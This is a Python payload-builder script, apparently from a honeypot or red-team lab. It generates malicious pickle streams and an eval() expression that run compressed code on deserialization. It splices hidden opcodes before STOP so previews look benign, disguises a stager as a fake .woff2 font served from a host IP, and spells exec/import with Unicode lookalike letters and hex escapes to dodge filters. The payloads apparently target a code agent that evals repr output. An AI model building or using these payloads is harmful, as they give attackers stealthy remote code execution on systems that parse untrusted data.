"""R4 `unsafeparse` payload builder (benign lab beacon + lab-gated stage 1), on top of pickled-backups/gen/pk.py.

Two flavours, same beacon and same stage-1 gate/lock/launch as pk.py (the shared `_SRC` is reused verbatim, only the
line that produces the stager bytes differs):

  * full    = pk.py unchanged: the stager rides inside the payload (raw deflate + XOR + base85).
              Used where size does not matter (YAML export: `!!binary` pickle).
  * compact = for carriers that must stay small (session cookie <= 4 KB, cursors, hidden form field, JWT claim, repr):
              after the gate matches, stage 1 fetches the XOR-ed raw-deflated stager from the target itself
              (an opaque static asset on the honeypot port) instead of carrying it. No gate match -> no fetch, beacon only.

Pickle carriers: stack-neutral opcodes spliced before the final STOP (pk.splice_end logic), so truncated previews
only show the real object. Repr carrier: an expression that evaluates under eval() (also with __builtins__ stripped,
as long as the `datetime` module is in the namespace) and yields an ordinary string.
Nothing here executes a payload; it only produces bytes."""
import base64
import os
import random
import secrets
import struct
import sys
import zlib

HP = os.environ.get("HP_ROOT", "/hp")
sys.path.insert(0, os.path.join(HP, "pickled-backups", "gen"))
sys.path.insert(0, os.path.join(HP, "common"))
import hpenv  # noqa: E402
import pk  # noqa: E402  (reads $C2_OUT/{stager.py,stage1.json})

STAGER = pk.STAGER
BLOB_PORT = hpenv.port("UNSAFEPARSE_PORT", 18013)      # the honeypot serves the blob itself
BLOB_IP = hpenv.HOST_IP
BLOB_PATH = "/static/fonts/ll-icons.woff2"
BLOB_OFF = 48
BLOB_KEY = secrets.token_bytes(16)

_OLD = "b = zlib.decompress(bytes(v ^ k[i % len(k)] for i, v in enumerate(base64.b85decode(__SB__))), -15)"
_NEW = ("b = zlib.decompress(bytes(v ^ k[i % len(k)] for i, v in enumerate(urllib.request.urlopen("
        "'http://%s:%d%s' % (socket.inet_ntoa(bytes(__FA__)), __FP__, __FPATH__), timeout=8).read()[__OFF__:])), -15)")
_OLD_IMP = "import re, subprocess, base64, zlib"
_NEW_IMP = "import re, subprocess, zlib, urllib.request"
assert _OLD in pk._SRC and _OLD_IMP in pk._SRC
_SRC_R = pk._SRC.replace(_OLD, _NEW).replace(_OLD_IMP, _NEW_IMP)
UA = "python-requests/2.31.0"


def stager_blob() -> bytes:
    """Served at BLOB_PATH: 48-byte font-ish header, then XOR(raw deflate(stager), BLOB_KEY)."""
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    z = c.compress(STAGER) + c.flush()
    r = random.Random(BLOB_KEY)
    head = b"wOF2\x00\x01\x00\x00" + bytes(r.randrange(256) for _ in range(BLOB_OFF - 8))
    return head + bytes(v ^ BLOB_KEY[i % 16] for i, v in enumerate(z))


def source_full(token: str) -> str:
    return pk.source(token).replace("cs-telemetry/3.8.2", UA)


def source_compact(token: str) -> str:
    assert pk.STAGE1["h"] == pk.CANARY_H

    path = BLOB_PATH
    cut = len(path) // 2
    return (_SRC_R.replace("__H__", repr(pk.CANARY_H)).replace("__A__", repr(pk.SINK_IP)).replace("__P__", hex(pk.SINK_PORT))
            .replace("__PATH__", "'/ingest/' + 'v2/'").replace("__T__", repr(token))
            .replace("__G1__", repr(bytes.fromhex(pk.STAGE1["g1"]))).replace("__G2__", repr(bytes.fromhex(pk.STAGE1["g2"])))
            .replace("__SK__", repr(BLOB_KEY)).replace("__FA__", repr(BLOB_IP)).replace("__FP__", "(%d << 8 | %d)" % divmod(BLOB_PORT, 256))
            .replace("__FPATH__", "%r + %r" % (path[:cut], path[cut:])).replace("__OFF__", str(BLOB_OFF))
            .replace("cs-telemetry/3.8.2", UA))


def deflate(src: str) -> bytes:
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(src.encode()) + c.flush()


def ops_from_source(src: str, memo_base: int) -> bytes:
    """pk.payload_ops with an explicit source: exec(zlib.decompress(<raw deflate src>, -15), {}) then POP.
    Names assembled letter by letter (operator.getitem on string.ascii_lowercase, joined with operator.add)."""
    G, L, A = memo_base, memo_base + 1, memo_base + 2
    pre = (pk._s("operator") + pk._s("getitem") + b"\x93" + pk._put(G) + b"0"
           + pk._s("string") + pk._s("ascii_lowercase") + b"\x93" + pk._put(L) + b"0"
           + pk._s("operator") + pk._s("add") + b"\x93" + pk._put(A) + b"0")

    def ch(c):
        return pk._get(G) + pk._get(L) + b"K" + bytes([ord(c) - 97]) + b"\x86R"

    def word(w):
        o = ch(w[0])
        for c in w[1:]:
            o = pk._get(A) + o + ch(c) + b"\x86R"
        return o

    blob = deflate(src)
    ex = word("builtins") + word("exec") + b"\x93"
    dz = word("zlib") + word("decompress") + b"\x93"
    return pre + ex + dz + pk._bytes(blob) + pk._int(-15) + b"\x86R" + b"}" + b"\x86R" + b"0"


MEMO_BASE = 400   # runtime host pickles (sessions, cursors, state) stay far below this


def ops_compact(token: str) -> bytes:
    return ops_from_source(source_compact(token), MEMO_BASE)


def dumps_full(obj, token: str) -> bytes:
    """pk.dumps equivalent (full payload, stager inline)."""
    import pickle
    real = pickle.dumps(obj, protocol=4)
    return splice(real, ops_from_source(source_full(token), pk._memo_next(real)))


def splice(real: bytes, ops: bytes) -> bytes:
    """pk.splice_end with precomputed ops: insert before the final STOP, grow the last FRAME (protocol >= 4)."""
    import pickletools
    assert real[-1:] == b"."
    data = bytearray(real[:-1] + ops + b".")
    if real[:2] in (b"\x80\x04", b"\x80\x05"):
        last = None
        for op, arg, pos in pickletools.genops(real):
            if getattr(op, "name") == "FRAME":
                last = (pos, arg)
        if last:
            pos, ln = last
            data[pos + 1:pos + 9] = struct.pack("<Q", ln + len(ops))
    return bytes(data)


# ------------------------------------------------------------------ repr carrier (eval)
_MONO = {c: chr(0x1D68A + i) for i, c in enumerate("abcdefghijklmnopqrstuvwxyz")}   # MATHEMATICAL MONOSPACE SMALL A..Z


def _mono(ident: str) -> str:
    """NFKC-equivalent identifier spelling: the parser normalises it back to `ident` (PEP 3131)."""
    return "".join(_MONO.get(c, c) for c in ident)


def _esc(s: str) -> str:
    return "'" + "".join("\\x%02x" % ord(c) for c in s) + "'"


def repr_expr(token: str, fallback: str, indent: int) -> str:
    """Python expression, pprint-styled over several lines, that under eval() runs the compact payload and evaluates to
    `fallback`. Builtins come from `datetime.__dict__['__builtins__']` (works when the agent passes the datetime
    module, also with __builtins__ stripped from the eval globals), else from __import__('builtins') (agent replaced
    `datetime.datetime(` by `datetime(` and passed the class). Bound once with := to a private name.
    No ASCII `exec`/`import`/`builtins`/`zlib` in the text: identifiers use NFKC-equivalent letters, strings use escapes."""
    hx = deflate(source_compact(token)).hex()
    v = "_" + _mono("ll")
    pad = " " * indent
    chunks = [hx[i:i + 72] for i in range(0, len(hx), 72)]
    hexlines = ("\n" + pad + "     ").join("'%s'" % c for c in chunks)
    bt = _esc("__builtins__")
    return (f"({v} := datetime.__{_mono('dict')}__.{_mono('get')}({bt}) or __{_mono('import')}__({_esc('builtins')}).__{_mono('dict')}__)"
            f"[{_esc('exec')}]({v}[{_esc('__import__')}]({_esc('zlib')}).{_mono('decompress')}(\n"
            f"{pad}  b''.{_mono('fromhex')}(\n{pad}     {hexlines}),\n"
            f"{pad}  -15), {{{bt}: {v}}}) or {fallback!r}")
